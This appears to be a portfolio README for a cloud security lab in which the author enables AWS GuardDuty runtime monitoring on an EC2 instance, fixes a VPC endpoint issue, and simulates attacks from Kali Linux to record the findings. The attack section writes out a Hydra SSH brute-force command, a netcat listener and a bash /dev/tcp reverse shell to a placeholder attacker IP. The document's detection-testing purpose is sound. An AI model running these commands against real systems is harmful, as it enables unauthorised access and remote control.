<h1>🛡️ Cloud Detection and Response with AWS GuardDuty Runtime Monitoring</h1>

<h2>Description</h2>

This project demonstrates how to design, deploy, attack, and monitor a cloud environment using **AWS GuardDuty**, **Runtime Monitoring**, and **Malware Protection**.  
I built an isolated AWS environment centered around an Amazon Linux 2 EC2 instance and simulated multiple real-world attack techniques from a Kali Linux machine to analyze how GuardDuty detects malicious activity.

The focus was on understanding:

- How GuardDuty correlates network, DNS, CloudTrail, and runtime events  
- How the GuardDuty Runtime Agent enhances detection visibility  
- How misconfigurations (VPC endpoints, SG rules, IAM permissions) affect coverage  
- How GuardDuty classifies reconnaissance, brute-force, backdoor behavior, and malware  

<br>

---

<h2>Cloud Services, Tools, and Utilities Used</h2>

### **AWS Services**
- **Amazon GuardDuty**  
  - Foundational data sources  
  - EC2 Runtime Monitoring  
  - Malware Protection  
  - Threat Intelligence + DNS anomaly detection  
- **Amazon EC2**  
- **IAM Roles & Policies**  
- **VPC (Subnet, IGW, Route Tables)**  
- **Interface VPC Endpoints (PrivateLink)**  

---

### **Security Tools (Attack Machine)**

- **Kali Linux**  
- **Nmap** – Recon & port scanning  
- **Hydra** – SSH brute-force simulation  
- **Netcat** – Reverse shell listener  
- **EICAR** – Malware simulation  
- **dig/nslookup** – Suspicious DNS traffic generation  

<br>

---

<h2>Program Walk-through:</h2>

Below is a structured breakdown of each phase of the project.

---

<h1>Phase 1: AWS Environment & VPC Setup</h1>

I created a dedicated VPC with:

- A **public subnet**  
- An attached **Internet Gateway**  
- Proper routing to support outbound traffic  
- A monitored **Amazon Linux 2 EC2 instance** with:
  - Public IPv4 address  
  - SSH & HTTPS open for the lab  
  - IAM role for SSM + GuardDuty runtime  

📸 _Insert VPC, Subnet, IGW, and EC2 screenshots here_

<br>

---

<h1>Phase 2: Enabling GuardDuty & Runtime Monitoring</h1>

I enabled all GuardDuty features:

- CloudTrail monitoring  
- VPC Flow Logs  
- DNS Logs  
- **Runtime Monitoring** (EC2)  
- **Malware Protection**  

Runtime monitoring required the GuardDuty unified agent to be installed on the EC2 instance, which I validated using system logs and GuardDuty’s coverage panel.

📸 _Insert GuardDuty Dashboard, Runtime, and Malware Protection screenshots here_

<br>

---

<h1>Phase 3: Fixing GuardDuty Runtime Monitoring (VPC Endpoint Issue)</h1>

GuardDuty initially showed my EC2 instance as **Unhealthy** for runtime monitoring.

After investigating logs and AWS documentation, I discovered the root cause:

### ❌ Missing GuardDuty Data-Plane VPC Endpoint  
Runtime telemetry couldn't reach GuardDuty without the correct PrivateLink endpoint.

### ✔ Fix implemented

1. Created the correct **Interface VPC Endpoint** for GuardDuty in the same **AZ** as my EC2 instance  
2. Attached a Security Group allowing HTTPS (443) from the EC2 SG  
3. Restarted the GuardDuty runtime agent  
4. Confirmed **1/1 healthy EC2 instances** in the GuardDuty Coverage panel  

📸 _Insert Runtime Unhealthy → Healthy screenshots and VPC Endpoint setup screenshots here_

<br>

---

<h1>Phase 4: Attack Simulations from Kali Linux</h1>

Once the environment was fully monitored, I launched several attacks from a Kali Linux machine to observe GuardDuty’s detection capabilities.

<br>

<h2>🔍 Attack 1 — Nmap Reconnaissance</h2>

Performed a full-port Nmap scan:

- Host discovery  
- Service detection  
- Version probing  

Expected detection:  
**Recon:EC2/Portscan**

📸 _Insert Nmap screenshots here_

<br>


<h2>🔑 Attack 2 — Hydra SSH Brute Force</h2>

Using Hydra and a password list:
hydra -l ec2-user -P rockyou.txt ssh://<EC2_PUBLIC_IP>

Expected detection:  
**UnauthorizedAccess:EC2/SSHBruteForce**

📸 _Insert Hydra screenshots here_

<br>

<h2>📡 Attack 3 — Reverse Shell from EC2 → Kali</h2>

On Kali:

nc -lvnp 4444

On the EC2 instance:

```bash
bash -i >& /dev/tcp/<KALI_PUBLIC_IP>/4444 0>&1
```

Expected detection:

Execution:Runtime/ReverseShell

Behavior:EC2/NetworkBackdoor

📸 Insert reverse shell screenshots here

<br> <h2>🦠 Attack 4 — Malware Simulation (EICAR Test File)</h2>

I downloaded the harmless EICAR test file to simulate malware behavior.

Expected detection:

Trojan:EC2/MaliciousFile

Malware:Behavior/Execution

📸 Insert EICAR screenshots here

<br> <h2>🌐 Attack 5 — Suspicious DNS / Possible C2 Activity</h2>

I generated DNS queries to random suspicious-looking domains to mimic command-and-control traffic.

Expected detection:

Backdoor:EC2/DNSExfiltration

Trojan:EC2/DGADomainRequest

📸 Insert DNS-based activity screenshots here

<br>

<h1>Phase 5: GuardDuty Findings & Analysis</h1>

GuardDuty successfully captured multiple attack stages:

Findings included:

Recon:EC2/Portscan

UnauthorizedAccess:EC2/SSHBruteForce

Execution:Runtime/ReverseShell

Trojan:EC2/MaliciousFile

Suspicious DNS Activity

Behavior:EC2/NetworkBackdoor

GuardDuty provided detailed contextual information including:

Affected instance metadata

Process-level events

Network events

Attack source IP

Threat intelligence matches

📸 Insert GuardDuty findings screenshots here

<br>
<h2>Lessons Learned</h2>

Runtime Monitoring provides deep behavioral insight
It surfaces process-level actions like reverse shells that VPC logs alone cannot detect.

GuardDuty is sensitive to network misconfigurations
Without the correct PrivateLink endpoint, runtime monitoring cannot function.

Cloud security relies heavily on correct IAM + SG rules
Every successful detection depended on correct scoping and permissions.

EICAR is a safe and powerful way to test malware detection

GuardDuty findings tell a clear “attack story”
From recon → brute-force → compromise → C2 behavior.

<br>
<h2>Future Improvements</h2>

If expanding the project, I would:

Integrate GuardDuty → AWS Security Hub

Use AWS Detective for deeper investigation

Build automated responses (quarantine instance, SG updates)

Add EKS cluster for Kubernetes Runtime Monitoring

Forward GuardDuty findings to Splunk or ELK for SIEM correlation

<br>
<h2>Conclusion</h2>

This project provided hands-on experience building, attacking, and monitoring a cloud environment using AWS GuardDuty.
Through simulated adversarial activity — from port scans to reverse shells — I validated how GuardDuty captures, classifies, and prioritizes threats.

This lab significantly strengthened my understanding of:

Cloud workload protection

AWS threat detection architecture

Runtime-level behavioral analysis

Cloud attack techniques and defense strategies
